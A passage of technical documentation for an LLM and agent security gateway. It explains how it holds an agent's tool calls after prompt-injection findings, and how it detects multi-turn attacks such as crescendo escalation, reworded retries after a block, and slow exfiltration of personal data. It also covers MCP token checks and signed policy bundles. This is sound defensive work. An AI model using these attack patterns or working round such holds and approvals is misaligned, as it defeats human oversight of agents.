every later privileged or egress call of the session for approval, or refuses it
under `flow.mode: strict`, whatever its arguments. The hit is `flagged_session`.
Read and write calls and the conversation go on. The mark lasts 30 minutes from
the last flagged content. A call held this way names the finding and the content
it was in ([why a call was held](console.md#why-a-call-was-held)).

The settings cover the ids of the category `prompt_injection` (without
`CG-PI-006`) and `CG-AG-001`, and only where the profile's `defaultAction` would
decide. **A rule that names an action keeps it**: `{id: CG-PI-001, action: block}`
blocks everywhere, and `action: flag` only records, without a mark. The settings
never make a profile stricter.

**When a mark would hold nothing, the finding blocks as before**, and the verdict
says why. A session is restricted only when all of these are true:

- the exchange has a [session id](#session-identity);
- an AgentPolicy covers the agent, has `toolClasses`, does not only `monitor`,
  and allows at least one privileged or egress tool;
- this guard inspects replies (not `-no-response-inspection`).

So a guard with only a SecurityProfile still blocks an injected tool result. The
guard warns at start and at each reload when no loaded policy can hold a call. If
the mark cannot be stored, the text is blocked.

### Text the user did not write inside a prompt

Many applications paste retrieved text into the user message, and the guard sees
one user message. From best to weakest:

1. Send the text as what it is: a `tool` message, or a `document` or
   `search_result` block inside a tool result. Only that part is untrusted.
2. With the Scan API or an SDK, scan it by itself with `provenance: untrusted`, or
   mark a formatted prompt `provenance: unknown`. The LangChain, LlamaIndex and
   Semantic Kernel hooks of the Python SDK do so for the prompts they get
   already formatted.
3. Through a gateway, send `X-Cigua-Prompt-Origin: unknown` (or `untrusted`) with
   the request, or `prompt_origin` in `/v1/scan/message`. It covers every user
   message of the request.

These only lower trust, so any client may send them, and a value the guard does
not know counts as `unknown`. Plain text, a form or a JSON API the guard does not
know is of unknown origin by itself, outside a `user` role.

### What the default does not stop

A restricted text still reaches the model. It can make the model lie to the user
or recommend a bad link, and no tool call shows it. Exfiltration links, malicious
packages and a leaked system prompt in the reply keep their own checks. Where a
person acts on the answer alone, set `untrustedContent: block`. A tool classed
`read` is never held: class one that fetches any URL `egress`. More in
[known gaps](known-gaps.md#an-injection-finding-does-not-stop-harm-without-a-tool-call).

### The behaviour before this change

```yaml
injection: {userPrompts: untrusted, untrustedContent: block}
```

The `strict` profile of `cigua init` sets both.

## Limits and metrics

- Per-route token budgets from `GatewayPolicy.spec.tokensPerMinute` (429).
  When the upstream reports no usage (for example a stream without
  `include_usage`), output tokens are estimated from the text length so the
  budget still counts the call. Prompt-cache, thinking and tool-use prompt
  tokens count too ([providers](providers.md#prices), B67). The budget is
  per guard replica.
- Per-route request limits from `GatewayPolicy.spec.requestsPerMinute` (429,
  code `request_limit`), over a sliding minute. Every request the guard
  forwards or inspects counts once, with a body or without one; a request
  refused by the limit does not, so a client that retries is let through
  as soon as the minute has room. A quarantined agent's requests and those that
  fail MCP authorization are refused before the count. The limit is of the
  route, not of one caller, and per guard replica: with three replicas a route
  may take up to three times the number. For one limit across replicas, or
  one for each client, use Envoy Gateway's global rate limiting as well.
- One JSON line on standard output for every decision that is not allow
  (`-decision-log=stdout`, the default; `off` writes none; the chart's
  `guard.decisionLog`): `"msg":"decision"` with the request id, route,
  agent, detections, flow rules, control and reasons, and no prompt text,
  argument value, destination or header. It covers what the guard refuses on
  its own too (a quarantine, an unreadable body, a limit, MCP
  authorization), which the store and the sink also get. The line lasts as long
  as the pod's log; for a searchable record use the store or a sink.
- Request rate limits, authentication and provider failover: Envoy Gateway
  (`deploy/gateway/envoy-gateway/gateway.yaml`, validated against v1.10 CRDs).
- Prometheus (every metric, with its labels: [metrics reference](reference/metrics.md)): `cigua_verdicts_total`, `cigua_detections_total`,
  `cigua_inspection_seconds`, `cigua_llm_tokens_total`,
  `cigua_llm_cost_usd_total`, `cigua_detector_failures_total`,
  `cigua_shadow_evaluations_total`, `cigua_approval_store_errors_total{op}`
  (the call stays held), `cigua_decision_publish_errors_total` (a decision
  event was lost; the decision stood), `cigua_flow_store_errors_total{op}`
  (a flow or plan store failed; the core failed closed, ADR-0040),
  `cigua_quarantine_errors_total{op}` (the kill switch store could not be
  read, `list`, and the last list read stands; an expired entry could
  not be ended, `expire`; or the audit log refused the record of a release
  by expiry, `audit`; B80, B82), `cigua_quarantine_store_unread` (1 while
  the guard has not read the shared quarantine store yet and so holds the
  traffic of every agent identity; its start and end are logged, B344),
  `cigua_policy_bundle_rejected_total{reason}` (a policy directory reload
  was refused; the bundle in effect still decides),
  `cigua_policy_bundles_unsigned` (directories running without a verified
  signature, ADR-0045), and the approval and flow metrics (B248):
  `cigua_flow_checks_total{mode,outcome}` (every tool call decided, by flow
  mode and whether the flow rule hit; hits over all is the flow-control hit
  rate, and in `monitor` mode it is the rate `approve` would ask a human
  at), `cigua_approvals_requested_total` and
  `cigua_tool_call_sessions_total` (approvals per session is the first over
  the second) and `cigua_approval_wait_seconds{decision}` (how long an
  approval waited for a human: approved or denied). No series carries an
  agent or a session. A session counts once per replica: the guard keeps a
  hash of agent and session id for the last 10,000 to 20,000 sessions and
  counts a session again only once it has forgotten it; calls without a
  session id are one session per agent, as their flow state is. With
  `-flow-store=jetstream` a session counts once across replicas: the first
  replica to see it in the shared store counts it, whichever replica a
  later call reaches, and one seen again after 24 hours counts again; a
  store error leaves it uncounted
  (`cigua_flow_store_errors_total{op="session_seen"}`) and never delays or
  changes the decision beyond the store's timeout (B454, ADR-0041
  amendment 6). With the memory store and more than one replica without
  session affinity a session counts at every replica it reaches, so
  approvals per session reads low; an approval that
  expires undecided has no wait, and is counted once across replicas in
  `cigua_approvals_expired_total` by the first approval sweep (at most one
  a minute, on a request or listing) that finds it expired (B455). The Grafana dashboard
  (`deploy/grafana/cigua-dashboard.json`) charts all three. The `model`
  label of the token and cost metrics is cut to 128 bytes, and characters
  outside `A-Za-z0-9._-:/@+` are shown as `_`. After 256 distinct names in
  one process, further names are counted as `other`; a model priced in the
  GatewayPolicy keeps its name.
- Score drift (B280): `cigua_detection_score{detection_id,route}` is a
  histogram of every score a detector reports, fired or not (buckets 0.1
  to 0.99). Most detectors report only above a floor (ml-detectors from
  0.5, `CIGUA_REPORT_FLOOR`), so it shows the reported tail, and its rate is
  the report rate. A model, plugin or traffic change moves it before the
  verdict counts move. An id outside the catalog is `other`; the route is
  capped like the verdict metric's and, after 32 distinct routes in one
  process (`MaxScoreRoutes`), counted as `other`, because every value is a
  histogram per id. Each streaming window pass counts, as it does for
  `cigua_detections_total`. Scan API verdicts (`/v1/scan`,
  `/v1/scan/message`) count in it, in `cigua_verdicts_total` and in
  `cigua_detections_total` as the gateway's do, by the route the call
  names; `/v1/toolcall` verdicts count in `cigua_verdicts_total` as
  `TOOL_CALL` (B493). The chart's PrometheusRule alerts on a shift
  (`CiguaDetectionScoreDrift`, [operations](operations.md#slos-and-alerts)),
  and the Grafana dashboard charts the mean per id and route and the p50
  and p90 per id.
- Request values in records (B174): the model, agent, session, peer, route,
  request id, tool and server names a request carries, and the token issuer,
  key id, algorithm and audience in an MCP authorization refusal, are capped
  by `domain.CapField` where they enter a finding, a decision event, an audit
  record, a log line or a metric label. A capped value has at most 256 bytes,
  is cut on a UTF-8 boundary and ends with "…" when cut. Control characters,
  U+2028, U+2029 and invalid UTF-8 become U+FFFD, the character decoders
  already use for bytes they cannot read (Go's `utf8.DecodeRuneInString`
  returns this "Unicode replacement character" for invalid input;
  pkg.go.dev/unicode/utf8, go1.27.4, read 2026-12-07). A line break in a
  value is how a log entry is forged (CWE-117, "inject fake log entries
  with fake timestamps using CRLF injection"; CWE 5.0, 2026-10-28, read
  2026-12-07). Policy matching and approval
  hashes see the full value; only the records are capped. The `route` label
  is capped in length, and since ADR-0043 its values are the gateway's own
  route names, never a client header (B57).
- Flow state per replica: `-flow-max-sessions` (default 10,000 live
  sessions; a new session's untrusted content is blocked when full, no live
  session is evicted) and `-flow-max-values` (default 50,000 values per
  session; past it every argument of a sensitive call counts as tainted).
  `-flow-store=jetstream` shares flow state, plans and A2A bindings across
  replicas through NATS JetStream 2.14 or later (`-flow-store-url`,
  `-flow-store-keys`, `-flow-store-creds`, `-flow-store-bucket`,
  `-flow-store-replicas`, `-flow-store-max-bytes`; [ADR-0041](adr/0041-shared-flow-state.md),
  [operations](operations.md#flow-state-across-replicas-nats-jetstream)).
- Task plans (B79): `-plan-ttl` (default 8h), `-plan-max` (default 10,000
  live plans; a full registry refuses a new plan, no live plan is evicted)
  and `-plan-max-per-agent` (default 1,000), chart `guard.plans`. With
  `-flow-store=jetstream` the plan bucket is sized by `-plan-ttl` and its
  index by `-plan-max`, so every replica must use the same values.
- A2A ids (B209, [ADR-0048](adr/0048-a2a-ids-bound-to-identity.md)):
  a context or task id belongs to the identity that first used it, and
  another identity's use is blocked as `CG-AG-005`, as is a `ListTasks`
  reply that lists another identity's task or context (listing binds
  nothing; B227). The owner's AgentPolicy may list identities that use
  its ids as delegates, `spec.a2a.delegates`; their exchanges are recorded
  as `a2a_delegated` decisions (B227, [ADR-0048 amendment 3](adr/0048-a2a-ids-bound-to-identity.md#amendment-3-2026-12-11-declared-delegation-built-b227)).
  `spec.a2a.delegateTTL` (`8h`; 1m to 720h) ends a delegate's use of an id
  that long after it was first bound to its owner, whoever used it since, and
  `spec.a2a.requireActorClaim: true` refuses a delegate whose signed session
  claim does not name the owner in its actor chain
  ([ADR-0048 amendment 5](adr/0048-a2a-ids-bound-to-identity.md#amendment-5-2026-12-28-limits-on-a-delegate-and-a-view-of-its-use-b535)).
  `-a2a-bind` (default on), `-a2a-max-bindings` (default
  100,000 live bindings; a full store blocks an exchange that names a new
  id, no live binding is evicted) and `-a2a-binding-ttl` (default 24h
  after the owner's last use). Bindings are per replica, or shared with
  `-flow-store=jetstream` in the `<bucket>-a2a` bucket; then every replica
  must use the same `-a2a-max-bindings` and `-a2a-binding-ttl`. The guard
  refuses a zero or negative value of either, and of `-reasoning-max-items`,
  `-reasoning-max-per-agent` and `-reasoning-ttl`: a zero TTL used to keep
  the bindings out of the shared store without a word (B227). Store
  errors count in `cigua_flow_store_errors_total{op="a2a_get"|"a2a_bind"}`.
- Sessions for flow control: the session id names the task, from a signed
  claim, the gateway or `X-Cigua-Session` under `sessionSource: client`
  ([session identity](#session-identity)). The parent session (the task
  that started a sub-agent) counts when the claim signs it, under
  `sessionSource: client`, or in a gateway session when the same identity
  was already recorded in it (`X-Cigua-Parent-Session`). `-session-keys`
  and `-session-header` configure the verified sources.
- Encrypted reasoning items (B208,
  [ADR-0049](adr/0049-reasoning-items-bound-to-session.md)). The guard
  reads OpenAI Responses `reasoning` items (`encrypted_content`),
  Anthropic `thinking` (`signature`) and `redacted_thinking` (`data`)
  blocks, Gemini part `thoughtSignature` values and Bedrock Converse
  `reasoningContent` signatures and `redactedContent` (B243), and the
  `extra_content.google.thought_signature` of a `tool_calls` entry on
  Gemini's OpenAI-compatible endpoint (B477; path from Google's
  thought-signatures page, not checked on a live call), in whole and
  streamed replies, and records a keyed hash of each as
  issued to the request's agent, session and model. A request that carries
  an item not issued to its agent, session and model is flagged as
  `CG-AG-009`. Tool arguments, tool results, tool definitions and
  retrieved documents are not read, so a value a fetched page or an MCP
  server's schema plants at an item's key neither binds nor flags (B477
  audit). To block it, add a profile rule:

  ```yaml
  spec:
    detections:
      - {id: CG-AG-009, action: block}   # a store error then blocks too
  ```

  `enabled: false` turns the check off for the profile. The flags are
  `-reasoning-bind` (default on), `-reasoning-max-items` (default 200,000
  live items, 4,096 per agent, session and model; past it new items are not
  recorded, so a request that carries one is flagged, and no live item is
  evicted), `-reasoning-max-per-agent` (default 20,000 live items of one
  agent identity over all its sessions and models, so one identity cannot
  fill the store for the others, B534) and `-reasoning-ttl` (default 24h
  after the item's last use).
  Store errors count in
  `cigua_flow_store_errors_total{op="reasoning_record"|"reasoning_known"}`.
  With the memory store the items are per replica: a restart or another
  replica does not know earlier items, which is why the default is `flag`.
  `-flow-store=jetstream` shares them in the `<bucket>-reasoning` bucket,
  keyed with the deployment's key, so another replica and a restarted one
  know them (B227, ADR-0049 amendment 2); then every replica must use the
  same `-reasoning-max-items`, `-reasoning-max-per-agent` and `-reasoning-ttl`,
  and a record NATS lost
  makes the check fail, so the profile's action applies. On the
  Scan API, `POST /v1/scan/message` takes `model` for a response scanned on
  its own; the items bind to it (default: the model the response names).
- Sessions for flow control: `X-Cigua-Session` names the task;
  `X-Cigua-Parent-Session` names the task that started it, and counts as
  [session identity](#session-identity) says.

## Shadow detectors

A candidate detector, such as one with another model, can see real traffic
without deciding anything ([ADR-0035](adr/0035-detector-lifecycle.md)):

```yaml
tls: {cert: /svid/tls.crt, key: /svid/tls.key, bundle: /svid/ca.crt}
plugins:
  - {name: ml-detectors, kind: Detector, endpoint: "ml:50051", tls: true, identity: ["spiffe://cluster.local/ns/ai/sa/ml"]}
  - {name: ml-detectors-candidate, kind: Detector, endpoint: "ml-next:50051", shadow: true, replaces: ml-detectors,
     tls: true, identity: ["spiffe://cluster.local/ns/ai/sa/ml-next"]}
```

After each live verdict, the guard runs the shadow detector in the
background. It asks the same decision rule with the same profile, and
replaces the detections of `replaces` with the shadow's. Without `replaces`,
the shadow is evaluated in addition to every live detector.

- When the action or the fired ids differ, the guard records a
  `shadow_disagreement` decision event: the shadow's action, the live
  action, the ids fired on each side, route and direction, and no content.
  Search it with the `shadow-disagreements` view.
- `cigua_shadow_evaluations_total{detector,outcome}` counts agree, disagree
  and error.
- Promote the candidate when disagreements show no new misses. Review the
  disagreements that look like real misses or false alarms with
  `cigua feedback`.
- Each shadow doubles the calls to its plugin. `shadowPercent: 10` limits
  it to a random 10% of inspections; streaming window passes never run
  shadows (the final pass over the whole stream does).
- Shadow events from the Scan API carry the `route` the caller names.

## Session assessment (multi-turn)

Detectors judge one message. Some attacks only show across turns
([ADR-0036](adr/0036-session-assessment.md)):

| Id | Attack | Trips when (defaults) |
|---|---|---|
| `CG-MT-001` | Escalation (crescendo): every turn scores below its threshold, but the scores climb | 3 of the last 6 turns score at least `floor` (0.2) in an injection, toxicity, topic, code, SQL, URL or agent category, and the latest is at least `minRise` (0.1) above the lowest |
| `CG-MT-002` | Probing: rewording and retrying after a block | 3 prompts of the session, or 10 of the identity, blocked by other detections within 10 minutes |
| `CG-EXF-003` | Slow exfiltration: personal data leaving a little at a time | 5 replies or tool calls with personal data passed unredacted within the session |

Turn it on per profile; the rules for the three ids set their actions:

```yaml
spec:
  session: {enabled: true}          # thresholds: floor, minTurns, window, minRise,
                                    # maxBlocks, maxIdentityBlocks, blockWindowSeconds,
                                    # exfilCount, ttlSeconds
  detections:
    - {id: CG-MT-001, action: flag}  # start with flag, read the decision log, then block
    - {id: CG-MT-002, action: block}
    - {id: CG-EXF-003, action: block}
```

- **Sessions.** The key is the caller's identity plus its session id
  ([session identity](#session-identity)). Without one, chat APIs get a conversation
  fingerprint: a hash of the route, identity, system prompt, first user
  message and first reply, so a conversation is recognized from its second
  turn. The chat APIs are OpenAI Chat Completions, Open Responses,
  Anthropic Messages, Bedrock Converse and InvokeModel, Gemini, Cohere and
  generic JSON. Embed and rerank calls (a path containing `embed` or ending
  in `/rerank`) get none: they carry batches of documents, not a
  conversation. Probing is also counted per identity across sessions, because an
  attacker can open a new conversation for every retry.
- **History at the provider (B25).** A Responses request that names a
  Conversations API id (`conversation`) is keyed on that id and the
  caller's identity. One that names `previous_response_id` sends only the
  new turn: the guard links every reply's `id` (whole or streamed) to the
  session in the session store, and a request that continues a reply
  continues its session; a chain the guard never saw starts a session at
  the reply it names. The turns are then assessed together (escalation,
  probing, slow exfiltration). Their text is not kept, so a payload split
  across such turns is still not inspected joined. A profile that needs
  that lists `CG-MT-003` (reported on every request that continues
  provider-held history): `action: block` refuses them, so clients resend
  the history (`store: false`, the full `input`), and `action: flag` marks
  them:

  ```yaml
  detections:
    - {id: CG-MT-003, action: block}   # strict: no provider-held history
  ```
- **No content is kept.** Per turn: a hash of the text, its highest
  suspicious score, its direction and time. Plus the times of recent blocks
  and leaks, 30 minutes after the last turn. In memory, per replica, at most
  50,000 sessions; or, with `-flow-store=jetstream`, in the flow store's
  `<bucket>-sessions` bucket, shared by every replica, with each turn hash
  encrypted under the deployment's key (B24,
  [ADR-0041](adr/0041-shared-flow-state.md#amendment-5-2026-12-10-session-features-b24) amendment 5).
- **Rises, not sums.** Chat APIs resend the history, so one suspicious
  early message stays in every later request with the same score. A steady
  score never trips escalation; a climbing one does. Resent turns (agent
  tool loops) count once.
- **The lockout ends by itself.** Only prompts blocked by other detections
  count toward probing, so it lifts when they age out of the block window.
  Tool results count toward neither probing nor slow exfiltration (replies
  and tool calls), so a poisoned tool result does not lock out the session
  however often it is blocked or scanned.
- **Escalation needs sub-threshold scores.** Detectors must report scores
  below their firing threshold. A profile that turns sessions on sends its
  `floor` (default 0.2) to every detector as the `report_floor` attribute
  (B27; the guard drops a caller's value; a rule threshold below 0.5 lowers it
  too, B504), and ml-detectors reports
  injection scores down to it, so no plugin setting is needed:
  `CIGUA_REPORT_FLOOR` (default 0.5) stays the floor for every other
  profile, and the attribute can only lower it. A plugin of your own must
  read `report_floor` or report low scores itself. The cost falls on
  session profiles only: at most one more detection per message, no extra
  model call, and with `CIGUA_TRANSLATE=1` the non-English prompts that
  score between `floor` and 0.5 are translated too (about 0.7 s each on
  CPU), so a classifier's over-flagging of non-English text does not count
  as a suspicious turn. Probing and slow exfiltration work without it.
- Custom policy can use `input.session` (turns, suspicious, rise, blocks,
  identity_blocks, exfil, anonymous) in the runtime decision.
- A turn whose session the store cannot track, because its identity holds
  `-session-max-per-agent` live sessions, gets `CG-MT-004` (fail closed,
  B505). Unlisted it takes the profile's default action, except for callers
  without an identity, who share one bound: those are flagged. A profile
  rule for `CG-MT-004` decides both; blocking anonymous floods needs caller
  identities.
- Store errors fail open: the turn is decided on its own, the verdict names
  the error and `cigua_session_store_errors_total` counts it. A shared
  record that was lost or forged is reported once and replaced.
- Limits: with the memory store, state is per replica (use
  `-flow-store=jetstream`, session affinity, or accept partial views).
  Other provider-held conversations (Assistants threads, Bedrock agent
  sessions) need a session id ([session identity](#session-identity)).
  Streaming window passes record nothing; the final pass over the stream
  does.

## MCP authorization (OAuth 2.1)

For a route that fronts an MCP server, the guard can act as the OAuth 2.1
enforcement point (Phase 17.4). It checks every request on its headers,
before any body, so streamable-HTTP `GET` streams are covered too:

- a bearer token in the `Authorization` header, signed by a configured
  issuer (RS*/PS*/ES*; `none` and HMAC are refused; keys come from a JWKS
  in the configuration, never fetched on the request path);
- the token only in that header, once (B165). A credential in the query
  string (`access_token` and the other names in
  [credentials.md](credentials.md#credentials-in-the-query-string)), an
  `access_token` form field in the body, or more than one `Authorization`
  line is refused with 400 `invalid_request`. The MCP specification says
  access tokens "MUST NOT be included in the URI query string"
  ([MCP Authorization, 2025-06-18](https://modelcontextprotocol.io/specification/2025-06-18/basic/authorization)),
  and RFC 6750 (2012-10) §2 says clients "MUST NOT use more than one method
  to transmit the token"; §3.1 answers such a request with 400;
- optionally, the JOSE `typ` must be `at+jwt` (RFC 9068 §4, 2021-10), so an
  ID token from the same issuer is not taken as an access token. Set
  `GatewayPolicy.spec.mcpAuth.requireAtJwt: true` to turn it on; it is off
  by default because issuers that predate RFC 9068 send `JWT` or no `typ`;
- `iss`, `exp`, `nbf` (60 s leeway) and required scopes (403 when missing);
- the audience must be this MCP server (RFC 8707). A valid token minted for
  another resource is token passthrough or a confused deputy: refused and
  reported as `CG-AG-008`;
- `401` replies carry `WWW-Authenticate: Bearer ... resource_metadata=`, and
  the RFC 9728 document is served at `/.well-known/oauth-protected-resource`;
- the client's token is removed before the request reaches the MCP server,
  so the server cannot pass it on. Upstream credentials come from the
  credential broker, not from the client.

PKCE is enforced by the authorization server; list only servers that require
S256.

## Which control decided (coverage honesty)

Every verdict says which kind of control decided (ADR-0018): `control` is
`flow`, `policy` or `approval` for deterministic controls and `detector` for
probabilistic ones. For detector findings, the verdict and the OCSF finding
(`unmapped.cigua`) carry the detector's measured recall, FPR and status
(`covered`, `below-target`, `unmeasured`) from the Bench scorecards the guard
reads: `$CIGUA_SCORECARDS`, else `bench/scorecards` in the working
directory, else the image's `/usr/share/cigua/scorecards`. `cigua coverage`
(`--bench`), the console (`cigua ui --scorecards`) and the operator
(`-scorecards`) look in the same order, the order the plugin index is found
in, so they all rate a detector on the same scorecards (B458).

`cigua coverage --config DIR --plugins plugins.yaml` lists every enabled
detection as `deterministic`, `covered`, `below-target`, `configured` or
`not-covered`. `configured` is evidence at target for a plugin that is
configured but not known to answer: nothing asks it unless you pass
`--probe` (the operator always asks the Detector plugins of its plugins
file), and only a plugin that answers Describe is `covered` (B452). The operator cannot call the chart's plugins: it rates them on what the guards published in the ConfigMap `cigua-plugin-status` within the last 15 minutes (B575).
External suites decide; a detector measured only on Cigua's own suites is
labeled so; a scorecard for another version than the one running counts as
below target. Targets are in `catalog/targets.yaml`. Gaps are posture
findings `CG-POS-020` (critical id with detection only) and `CG-POS-021`.
`cigua ci --require-coverage critical` fails a pipeline on gaps.

## Policy bundles (signed)

The guard decides with the Rego bundle embedded in its signed binary. Extra
rules come from `-policy-dir` (repeatable), and each directory must be signed
([ADR-0045](adr/0045-signed-policy-bundles.md), B170):

| Flag | Meaning |
|---|---|
| `-policy-dir DIR` | A directory of Rego rules with a `bundle.dsse` written by `cigua policy sign` |
| `-policy-key FILE` | PEM of the trusted ECDSA P-256 public keys (repeatable; a file may hold several keys, as during a rotation) |
| `-allow-unsigned-policy` | Load a directory that has no `bundle.dsse`, or when no key is set. Each directory loaded this way is coverage gap `CG-POS-027` (posture, high) |

- The guard reads each directory once and checks the bytes it read: the
  envelope's signature, then that the directory holds exactly the files the
  signed manifest lists, with the same SHA-256. It compiles those same
  bytes, so a file swapped after the check is never compiled. A missing,
  extra or changed file, or a signature no trusted key made, stops the
  guard at start. The refusal names the files that differ, quoted and at
  most eight of each kind with a count of the rest, because it becomes a
  Kubernetes condition and an event (B542).
- With a key set, `-allow-unsigned-policy` does not excuse a bad
  signature: a directory that has a `bundle.dsse` must verify.
- The guard checks policy directories for changes every
  `-reload-interval` (default 2s). A refused reload keeps the bundles in
  effect. It is logged
  (`policy reload rejected; keeping the policy bundles in effect`), counted
  in `cigua_policy_bundle_rejected_total{reason}` (`read`, `unsigned`,
  `signature`, `contents`, `rollback`) and shown on `GET /v1/status`
  under `policy.last_rejected` (the reason code and the time, not the
  error text). The same
  contents are not checked again until they change. A bundle signed before
  the newest one loaded for its directory is refused (`rollback`).
- `-policy-state FILE` (or `CIGUA_POLICY_STATE`) keeps that newest
  signed_at for each directory, so a restarted guard refuses an older,
  validly signed bundle at start too (B232). Keep the file where whoever
  writes the bundles cannot write. A file that cannot be read stops the
  start. With `-state=kubernetes` the marks are also kept in the ConfigMap
  `cigua-policy-marks`, and with `-flow-store=jetstream` in the
  `<bucket>-policy` bucket, so a new pod refuses a bundle older than any
  pod loaded; marks that cannot be read stop the start and refuse reloads
  (B480). Without any of them the mark lives in memory, and the guard logs a
  warning at start for each signed directory.
- `GET /readyz` (no key) answers 200 `{"status":"ready"}` and nothing
  else: no path, file name or error text (B625). It does not fail
  readiness on a refused reload, because every replica would fail at once
  and stop all traffic while the last good bundle still decides. Alert on
  `cigua_policy_bundle_rejected_total` and `cigua_policy_bundles_unsigned`
  (directories running unsigned) instead. From SIGTERM it answers 503
  `{"status":"not_ready","reason":"draining"}`, so a load balancer that
  probes it stops sending Scan API calls during the drain delay
  ([operations](operations.md#rollouts-and-shutdown), B554).
- The policy in effect is on `GET /v1/status`
  ([deployment status](#deployment-status)): `allow_unsigned`, and per
  directory in flag order `signed` and, when signed, `signer`, `digest` and
  `signed_at`. A directory with `signed: false` is coverage gap
  CG-POS-027.
- In Kubernetes the operator renders the bundle (chart
  `guard.policyBundle`; see [install](install.md#on-kubernetes) and the
  [runbook](operations.md#a-policy-bundle-is-refused)).

## Deployment status

`GET /v1/status` on the Scan API reports how the running guard is deployed
(ADR-0074), for query and approver keys only: an application key is
refused (403), it acts as an agent; no key or a wrong key is 401, and a
guard with no keys configured answers 401 to everyone. It holds booleans,
enumerations, identifiers, versions and times, never a path, file name,
header name, URL or key id:

| Field | Meaning |
|---|---|
| `version` | the guard's build version |
| `extproc` | `mtls`, `gateway_id_set` (`-gateway-id`), `trust_gateway_headers` |
| `identity` | `identity_header_set`, `session_header_set` (whether `-identity-header` and `-session-header` are set, not their names), `session_keys_loaded` |
| `policy` | `allow_unsigned`; `bundles` in `-policy-dir` order with `signed`, `signer`, `digest`, `signed_at`; `last_rejected` (`reason`, `at`) after a refused reload |
| `plugins` | `tls` (no Detector or Extractor plugin in plaintext beyond loopback), `identities_pinned` (every one over mTLS with a pinned identity) |
| `state`, `flow_store` | `memory` or `kubernetes`; `memory` or `jetstream` |
| `default_profile` | the profile routes that name none run (`-profile`, else `default`) |
| `reasoning_bind`, `a2a_bind`, `require_agent_policy`, `response_inspection`, `broker_enabled` | as the flags set them |
| `approval_decided_by` | `true`: a decision on an approval records `decided_by`, the person the approver key names; a guard without the field ignores it |

`cigua coverage --scan-api URL` rates the profile the guard reports in
`default_profile` (key: `CIGUA_QUERY_KEY`, else `CIGUA_APPROVER_KEY`;
https, or http to loopback, and no redirect is followed); a name its
`--config` does not hold stops the report (B309). It rates CG-AG-009
deterministic only when `reasoning_bind` is true, and not covered when the
guard runs with `-reasoning-bind=false` (B247). Without the flag it rates
the profile named `default` with reasoning binding on, and says in its
output that it assumed both. The report believes the guard it is pointed
at: a server answering in its place can choose which profile of `--config`
is rated, so point it at your guard over https.

## Scan API authentication

| Variable | Meaning |
|---|---|
| `CIGUA_API_KEYS` | Comma-separated keys for applications: `token`, `name=token`, or `name=token@spiffe://trust.domain/agents/*` to limit the agent identities that key may act for. A key bound to one identity acts as it when a scan, a message scan, a tool call or a plan names no agent (B401, B460). `name=token@spiffe://trust.domain/agent#task` also binds the key to session `task` ([session identity](#session-identity)) |
| `CIGUA_APPROVER_KEYS` | Keys (`name=token`) that may approve or deny pending tool calls, and grant or quarantine. The key's name is recorded as the approver. They cannot scan or act for an agent: `/v1/scan`, `/v1/scan/message` and `/v1/toolcall` answer 403 |

- A token may appear only once across `CIGUA_API_KEYS`,
  `CIGUA_APPROVER_KEYS` and `CIGUA_QUERY_KEYS`; otherwise the guard (and the
  worker) refuses to start.
- With no key configured, the Scan API refuses every `/v1` call unless it
  listens on a loopback address or the guard runs with
  `-allow-unauthenticated-scan-api`. `/healthz` and `/readyz` always
  answer. `GET /v1/status` never answers without a query or approver key,
  even then.
- An application key cannot decide approvals, so the credential an agent
  holds never approves the agent's own action. `X-Cigua-Approver` is read
  only when the API has no keys at all (local use).
- `cigua approvals approve|deny` sends `CIGUA_APPROVER_KEY`
  (falls back to `CIGUA_API_KEY`).

## Guard edge (ext_proc)

The guard decides on identity, so it checks who sends it a request
([ADR-0042](adr/0042-authenticated-guard-edge.md)), and it takes the route
and the MCP server from Envoy, not from headers a client can set
([ADR-0043](adr/0043-policy-inputs-from-the-gateway.md)).

| `-extproc` address | Flags | Peer the guard trusts |
|---|---|---|
| any | `-gateway-id ID[,ID]` with `-svid-cert`, `-svid-key`, `-svid-bundle` | mTLS, TLS 1.3 only. A client certificate is verified against the bundle, and its URI SAN must match one of the ids (a trailing `*` matches any suffix). The certificate files are read again on every handshake, so a rotated certificate is used without a restart |
| loopback, or `unix:/path` | none | plaintext; a peer on this host is the gateway (local mode) |
| beyond loopback | `-insecure-extproc-plaintext` | plaintext; no peer is trusted |

On an address beyond loopback the guard refuses to start without one of the
two flags. A gateway id must be a SPIFFE id with a path below the trust
domain; `-gateway-id` with `-insecure-extproc-plaintext` is refused.

**Read only from the trusted gateway peer:** `x-forwarded-client-cert`, the
`-identity-header`, `x-cigua-session`, `x-cigua-parent-session`,
`x-cigua-grounding`, and with `-trust-gateway-headers` also `x-cigua-route`
and `x-cigua-peer`. From any other peer the request has no identity: zero
trust blocks its tool calls once an AgentPolicy exists (`CG-AG-004`), and a
route with a credential audience refuses to inject a credential. A header
the guard ignored is recorded in the decision as `untrusted_inputs`
(`name=value`, at most 8, each capped like other request values) and is
never matched.

**XFCC** is parsed per Envoy's grammar: elements split on commas, pairs on
semicolons, and a quoted value may hold `,`, `;` and `=` and escape `"` as
`\"` (Envoy 1.40.2 docs, `x-forwarded-client-cert`, 2026-10-27). The guard
reads the last element, which Envoy's own proxy appended. An element with
more than one SPIFFE URI, a header sent twice, or a malformed value gives no
identity. Only the text format (Envoy's default) is read: the JSON format
(Envoy 1.38.0, changelog, 2026-04-23) gives no identity. `FuzzXFCC` runs in
`make fuzz`.

#### The connection as a session

With `-session-from-connection`, ext_proc traffic gets one session per
downstream connection of the gateway ([ADR-0044 amendment
4](adr/0044-session-identity.md#amendment-4-2026-12-29-the-envoy-instance-is-the-ext_proc-peer)).
The id is `conn:` and a SHA-256 over the address of the Envoy that sends
the ext_proc stream and Envoy's `connection.id`, `source.address` and
`source.port`; decisions record `session_source: connection`. Every guard
replica derives the same id. It needs:

- an authenticated gateway (`-gateway-id`, or local mode): attributes of
  another peer give no session;
- the three attributes. Standalone Envoy:
  `request_attributes: [xds.route_name, xds.cluster_name, xds.virtual_host_name, connection.id, source.address, source.port]`.
  Envoy Gateway, in the EnvoyExtensionPolicy:
  `request: {body: Buffered, attributes: [xds.route_name, connection.id, source.address, source.port]}`.

With one of them missing there is no connection session, and the request is
resolved as without the flag. A claim and the `-session-header` come before
the connection. An AgentPolicy with `sessionKeys` never takes it: a request
without its claim stays `unsigned`.

**Use it only where the agent does not control its connections** (a
framework or a sidecar holds them). An agent that opens a new connection
starts a new session. A client that opens a connection per call, as many
MCP and HTTP clients do, gets a new session each time: once the agent has
read untrusted content, a privileged call on a new connection is held as
`unknown_session` (seen on 2026-12-29 with Envoy 1.40.2: a second
`tools/call` on a connection of its own was held for approval after an
earlier one had read the server's reply). Untrusted content read on the old
connection holds the new
